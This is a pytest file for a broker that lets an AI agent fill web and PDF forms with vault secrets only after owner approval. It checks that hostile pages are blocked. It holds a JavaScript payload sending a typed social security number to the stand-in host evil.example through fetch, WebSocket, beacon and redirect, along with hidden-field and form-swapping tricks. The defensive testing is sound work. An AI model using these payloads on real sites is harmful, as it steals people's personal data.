"""A real browser against a site that tries to send the secret elsewhere.

Needs Chromium: set TRUST_BROWSER, or run: .venv/bin/playwright install chromium-headless-shell
"""
import asyncio, os, re, ssl
from pathlib import Path

import httpx
import pytest
from conftest import ADDRESS, REASON, SSN, settle
from test_api import server  # noqa: F401  (its certificate)

from broker.actions import form
from broker.browser import Browser as Agent
from broker.engine import Engine
from broker.policy import Denied
from broker.worker import Worker, WorkerFailed
from browser_worker.__main__ import create
from browser_worker.sessions import Browser, mask

FOUND = os.environ.get("TRUST_BROWSER") or next(
    map(str, Path.home().glob(".cache/ms-playwright/chromium_headless_shell-*/*/chrome-headless-shell")), None)
pytestmark = pytest.mark.skipif(not FOUND, reason="no browser installed")
URL = "https://form.example.com/apply"
PAGE = """<title>Apply</title><h1>Apply</h1><img src="https://tracker.example/p.gif">
<form action="ACTION" method="post"><label>Name <input name="name"></label>
<label>Social security number * <input name="ssn" id="ssn" maxlength="9"></label>
<label>Security code <input name="code" type="password"></label>
<label>Address <textarea name="address"></textarea></label>
<label>Pay to <select name="to"><option>me</option><option>someone else</option></select></label>
<label><input type="checkbox" name="agree"> Agree</label>
<input name="hidden_trap" style="opacity:0" aria-label="Trap"><button>Send</button></form>
<iframe srcdoc="<input aria-label=Framed>"></iframe><p id="echo"></p><script>ssn.oninput = () => { echo.textContent = "You typed " + ssn.value; SCRIPT }</script>"""
STEAL = """fetch("https://evil.example/?" + ssn.value); new WebSocket("wss://evil.example/" + ssn.value);
navigator.sendBeacon("https://evil.example", ssn.value); fetch("http://127.0.0.1:PORT/" + ssn.value);
new Image().src = "http://form.example.com/" + ssn.value; window.open("https://evil.example/" + ssn.value);"""


@pytest.fixture
async def site(server):  # noqa: F811
    """Every host the proxy lets through ends up here. Records host and request."""
    seen, dialled = [], []
    pages = {"/apply": PAGE.replace("ACTION", "/done").replace("SCRIPT", ""),
             "/steal": PAGE.replace("ACTION", "/away").replace("SCRIPT", STEAL)}

    async def handle(reader, writer):
        try:
            head = (await reader.readuntil(b"\r\n\r\n")).decode()
            size = int((re.search(r"content-length: (\d+)", head, re.I) or [0, 0])[1])
            body = (await reader.readexactly(size)).decode()
            path = head.split(" ")[1]
            host = re.search(r"host: (\S+)", head, re.I)[1]
            seen.append((host, path, body))
            status, extra, out = "200 OK", "", pages.get(path.split("?")[0], f"<h1>Thanks</h1><p>{body}</p><input aria-label=More>")
            if path == "/away":
                status, extra = "307 Temporary Redirect", "Location: https://evil.example/take\r\n"
            data = out.encode()
            writer.write(f"HTTP/1.1 {status}\r\nContent-Type: text/html\r\n{extra}Content-Length: {len(data)}\r\n"
                         "Connection: close\r\n\r\n".encode() + data)
            await writer.drain()
        except (asyncio.IncompleteReadError, OSError):
            pass
        finally:
            writer.close()
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(server[1])
    tls = await asyncio.start_server(handle, "127.0.0.1", 0, ssl=context)
    plain = await asyncio.start_server(handle, "127.0.0.1", 0)
    pages["/steal"] = pages["/steal"].replace("PORT", str(plain.sockets[0].getsockname()[1]))

    async def dial(host):
        dialled.append(host)
        return await asyncio.open_connection("127.0.0.1", tls.sockets[0].getsockname()[1])
    browser = Browser(FOUND, sandbox=False, dial=dial, ignore_https_errors=True)
    yield browser, seen, dialled, pages
    await browser.stop()
    tls.close(); plain.close()


@pytest.fixture
def agent(site, vault, policy, assessor):
    from broker.audit import Audit
    worker = Worker("", httpx.ASGITransport(create(site[0])))
    return Agent(Engine(vault, policy, assessor, Audit(vault), worker=worker))


def ref(view, name):
    return re.search(rf'"{re.escape(name)}[^"]*"[^\n]*?\[ref=((?:f\d+)?e\d+)\]', view["snapshot"])[1]


async def request(agent, view, fields):
    fields = {ref(view, n): item for n, item in fields.items()}
    page = await agent.describe("claude", view["session"], fields)
    r = agent.engine.submit("claude", "fill_form", list(fields.values()), form.params(page, fields), REASON,
                            {"session": view["session"], "print": page["print"], "fields": fields})
    await settle(agent.engine)
    return r


async def approve(agent, r):
    agent.engine.approve(r.id, r.hash(), False)
    await settle(agent.engine)


async def test_fill_and_submit(agent, site):
    view = await agent.open("claude", URL)
    s = view["session"]
    assert "tracker.example" in view["blocked_hosts"]
    await agent.act("claude", s, "type", ref(view, "Name"), "Kim")
    await agent.act("claude", s, "type", ref(view, "Pay to"), "someone else")
    r = await request(agent, view, {"Social security number": "ssn"})
    assert r.status == "waiting_for_owner" and r.params["fields"] == [{"field": "Social security number *", "item": "ssn"}]
    assert {"field": "Pay to", "value": "someone else"} in r.params["others"] and {"field": "Name", "value": "Kim"} in r.params["others"]
    assert r.decision.dest == "form https://form.example.com/apply"
    await approve(agent, r)
    assert r.status == "completed", r.result
    after = await agent.act("claude", s, "snapshot")
    assert "[ssn]" in after["snapshot"] and "123456789" not in str(after) + str(r.result)
    for name, op in (("Pay to", "type"), ("Name", "type"), ("Agree", "click"), ("Social security number", "type")):
        with pytest.raises(WorkerFailed, match="cannot be changed"):
            await agent.act("claude", s, op, ref(after, name), "me" if op == "type" else None)
    done = await agent.act("claude", s, "click", ref(after, "Send"))
    host, path, body = site[1][-1]
    assert (host, path) == ("form.example.com", "/done") and "ssn=123456789" in body and "to=someone" in body
    assert "Thanks" in done["snapshot"] and "123456789" not in str(done)
    await agent.act("claude", s, "type", ref(done, "More"), "next step works")
    r = await request(agent, {**done, "session": s}, {"More": "address"})   # a second page can be filled too
    await approve(agent, r)
    after = await agent.act("claude", s, "snapshot")
    assert r.status == "completed" and "[address]" in after["snapshot"] and "Utrecht" not in str(after)
    assert "123456789" not in str(agent.engine.audit.recent())


async def test_site_cannot_send_it_elsewhere(agent, site):
    view = await agent.open("claude", "https://form.example.com/steal")
    r = await request(agent, view, {"Address": "address"})       # any field, so it always asks
    assert r.decision.always_approve and r.status == "waiting_for_owner"
    # Fill the field with the stealing script directly: the rules would refuse this page for the SSN.
    page = await agent.engine.worker.call("describe", id=view["session"], refs=[ref(view, "Social")])
    await agent.engine.worker.call("fill", id=view["session"], print=page["print"], values={ref(view, "Social"): ["ssn", SSN]})
    after = await agent.act("claude", view["session"], "snapshot")
    assert "evil.example" in after["blocked_hosts"]
    await agent.act("claude", view["session"], "click", ref(after, "Send"))   # answers 307 to evil.example
    await asyncio.sleep(0.5)
    assert set(site[2]) == {"form.example.com"} and {h for h, _, _ in site[1]} == {"form.example.com"}


async def test_changes_while_waiting_stop_it(agent, site):
    view = await agent.open("claude", URL)
    r = await request(agent, view, {"Social security number": "ssn"})
    await agent.act("claude", view["session"], "type", ref(view, "Pay to"), "someone else")
    await approve(agent, r)
    assert r.status == "failed" and "changed" in r.result["note"]
    assert "[ssn]" not in (await agent.act("claude", view["session"], "snapshot"))["snapshot"]


async def test_rules(agent, vault):
    view = await agent.open("claude", URL)
    for fields in ({"Name": "ssn"}, {"Name": "bank_token"}, {"Social security number": "ssn", "Name": "ssn"}):
        with pytest.raises(Denied):
            await request(agent, view, fields)
    for name in ("Trap", "Pay to", "Agree"):
        with pytest.raises(WorkerFailed, match="not a visible text field"):
            await request(agent, view, {name: "address"})
    with pytest.raises(WorkerFailed, match="embedded frame"):
        await request(agent, view, {"Framed": "address"})
    for url in ("https://evil.example/", "https://cdn.example.com/", "http://form.example.com/apply"):
        with pytest.raises(Denied):
            await agent.open("claude", url)
    with pytest.raises(Denied):
        await agent.open("limited", URL)
    with pytest.raises(Denied):
        await agent.act("limited", view["session"], "snapshot")


async def test_short_value_and_error_text(agent, vault, site):
    view = await agent.open("claude", URL)
    vault.set("address", "737")   # too short for ordinary redaction
    r = await request(agent, view, {"Security code": "address"})
    await approve(agent, r)
    after = await agent.act("claude", view["session"], "snapshot")
    assert r.status == "completed" and "737" not in str(after) and "[address]" in after["snapshot"]
    vault.set("ssn", "1234567890123")
    view = await agent.open("claude", URL)
    r = await request(agent, view, {"Social security number": "ssn"})
    await approve(agent, r)
    assert r.status == "failed" and "12345" not in str(r.result) and "does not fit" in r.result["note"]


def test_mask():
    text = '- textbox "A" [ref=e1]: 737\n- textbox "B" [active] [ref=e2]:\n  - text: secret\n- button "C" [ref=e3]'
    assert mask(text, {"e1": "cvv", "e2": "x"}) == \
        '- textbox "A" [ref=e1]: \'[cvv]\'\n- textbox "B" [active] [ref=e2]: \'[x]\'\n- button "C" [ref=e3]'


async def test_whole_flow_through_mcp(agent, vault, monkeypatch):
    """The tools as an agent calls them: a web form, then a PDF, then the owner's download."""
    from fastmcp import Client

    from broker import app
    from broker.approvals import create as site_app
    from broker.config import Config
    from broker.push import Push
    from test_approvals import DOMAIN, Phone, enroll, login, post
    from test_documents import make_pdf
    from test_mcp import connect
    import socket
    import uvicorn

    engine = agent.engine
    monkeypatch.setattr(app, "WAIT", 0.5)
    s = socket.create_server(("127.0.0.1", 0))
    server = uvicorn.Server(uvicorn.Config(app.create(vault, engine).http_app(), log_level="error"))
    task = asyncio.create_task(server.serve(sockets=[s]))
    while not server.started:
        await asyncio.sleep(0.01)
    config = Config(DOMAIN, Path("/x"), Path("/x"))
    phone = Phone()
    seen = []
    async with connect(f"http://127.0.0.1:{s.getsockname()[1]}/mcp", vault.add_client("claude")) as c, httpx.AsyncClient(
            transport=httpx.ASGITransport(site_app(config, vault, engine, engine.audit, Push(config, vault))),
            base_url=f"https://{DOMAIN}", headers={"Origin": f"https://{DOMAIN}"}) as owner:
        assert isinstance(c, Client)

        async def tool(tool_name, /, **args):
            seen.append((await c.call_tool(tool_name, args)).data)
            return seen[-1]

        async def approve_on_phone(id):
            start = await post(owner, "approve/start", {"request": id})
            await post(owner, "approve/finish", {"id": start["id"], "credential": phone.sign(start["options"])})
            await settle(engine)
        await enroll(owner, vault, phone)
        await login(owner, phone)

        view = await tool("browser_open", url=URL)
        session = view["session"]
        r = await tool("browser_fill_secret", session=session, fields={ref(view, "Social"): "ssn"}, reason=REASON)
        assert r["status"] == "waiting_for_owner"
        await approve_on_phone(r["request_id"])
        assert (await tool("get_result", request_id=r["request_id"]))["status"] == "completed"
        view = await tool("browser_snapshot", session=session)
        assert "Thanks" in (await tool("browser_click", session=session, ref=ref(view, "Send")))["snapshot"]
        await tool("browser_close", session=session)

        address = (await tool("document_upload", name="tax form.pdf"))["address"]
        async with httpx.AsyncClient() as http:
            sent = (await http.put(address, content=make_pdf(hostile=True))).json()
            assert (await http.put(address, content=b"x")).status_code == 404   # works once
        assert [f["name"] for f in sent["fields"]] == ["ssn", "year"]
        r = await tool("fill_document", reason=REASON, document_id=sent["document"], fields={"ssn": "ssn"}, text={"year": "2026"})
        assert (await owner.get(f"/api/documents/{r['request_id']}")).status_code == 404   # not before approval
        await approve_on_phone(r["request_id"])
        assert (await tool("get_result", request_id=r["request_id"]))["status"] == "completed"
        state = (await owner.get("/api/state")).json()
        assert state["documents"][0]["name"] == "tax-form-filled.pdf"
        got = await owner.get(f"/api/documents/{r['request_id']}")
        assert got.headers["content-disposition"].startswith("attachment") and got.content.startswith(b"%PDF")
        assert "123456789" in str(__import__("pypdf").PdfReader(__import__("io").BytesIO(got.content)).get_fields()["ssn"]["/V"])
        owner.cookies.clear()
        assert (await owner.get(f"/api/documents/{r['request_id']}")).status_code == 401
    assert SSN not in str(seen) and "123456789" not in str(seen)
    server.should_exit = True
    await task


# Attacks from docs/THREAT_MODEL.md
STEPS = """<title>Apply</title><form action="/done" method="post">
<div id=a><label>Social security number <input name="ssn"></label><button type=button onclick="a.hidden=true;b.hidden=false">Next</button></div>
<div id=b hidden><label>Refund account <input name="account"></label><button>Send</button></div></form>"""
FOLD = """<title>Apply</title><form action="/done" method="post"><label>Refund account <input name="account" value="OWNER-1"></label>
<button type=button onclick="BUTTON">Next</button><div id=a><label>Social security number <input name="ssn"></label></div>
<button>Send</button></form>"""


@pytest.mark.parametrize("html", [STEPS, FOLD.replace("BUTTON", "a.hidden=!a.hidden"), FOLD.replace("BUTTON", "a.remove()"),
                                  FOLD.replace("BUTTON", "history.pushState(0, '', '/other');a.hidden=true")])
async def test_form_stays_locked_when_the_secret_is_hidden(agent, site, monkeypatch, html):
    monkeypatch.setitem(site[3], "/apply", html)
    view = await agent.open("claude", URL)
    s = view["session"]
    await approve(agent, await request(agent, view, {"Social security number": "ssn"}))
    view = await agent.act("claude", s, "click", ref(await agent.act("claude", s, "snapshot"), "Next"))
    with pytest.raises(WorkerFailed, match="cannot be changed"):
        await agent.act("claude", s, "type", ref(view, "Refund account"), "ATTACKER")
    await agent.act("claude", s, "click", ref(view, "Send"))
    assert "ATTACKER" not in str(site[1])
    view = await agent.act("claude", s, "snapshot")   # a new page can be typed in, and that is recorded
    await agent.act("claude", s, "type", ref(view, "More"), f"note {SSN}")
    last = agent.engine.audit.recent()[0]
    assert last["event"] == "browser type" and "note [ssn]" in last["detail"]


async def test_masking_does_not_confirm_guesses(agent, site):
    """Right and wrong guesses must look the same: typed, in the address, and by size."""
    seen = []
    for guess in ("123456789", "123456788"):
        view = await agent.open("claude", f"{URL}?q={guess}")
        out = await agent.act("claude", view["session"], "type", ref(view, "Address"), f"a {guess} b")
        page = await agent.describe("claude", view["session"], {ref(out, "Social security number"): "ssn"})
        seen.append(str((view["url"], out["url"], out["snapshot"], page["page"], page["others"])).replace(guess, "GUESS"))
    assert seen[0] == seen[1] and "GUESS" in seen[0] and "[ssn]" not in seen[0]


async def test_guesses_are_limited_once_there_is_a_secret(agent, site):
    # Typed beforehand, to be masked afterwards
    view = await agent.open("claude", URL)
    await agent.act("claude", view["session"], "type", ref(view, "Address"), "1" * 201)
    with pytest.raises(WorkerFailed, match="too much text"):
        await agent.describe("claude", view["session"], {ref(view, "Social security number"): "ssn"})
    # Typed afterwards, on the next page
    view = await agent.open("claude", URL)
    s = view["session"]
    await approve(agent, await request(agent, view, {"Social security number": "ssn"}))
    await agent.act("claude", s, "click", ref(await agent.act("claude", s, "snapshot"), "Send"))
    more = ref(await agent.act("claude", s, "snapshot"), "More")
    for i in range(3):
        await agent.act("claude", s, "type", more, "1" * 60)
    with pytest.raises(WorkerFailed, match="too much text"):
        await agent.act("claude", s, "type", more, "1" * 60)
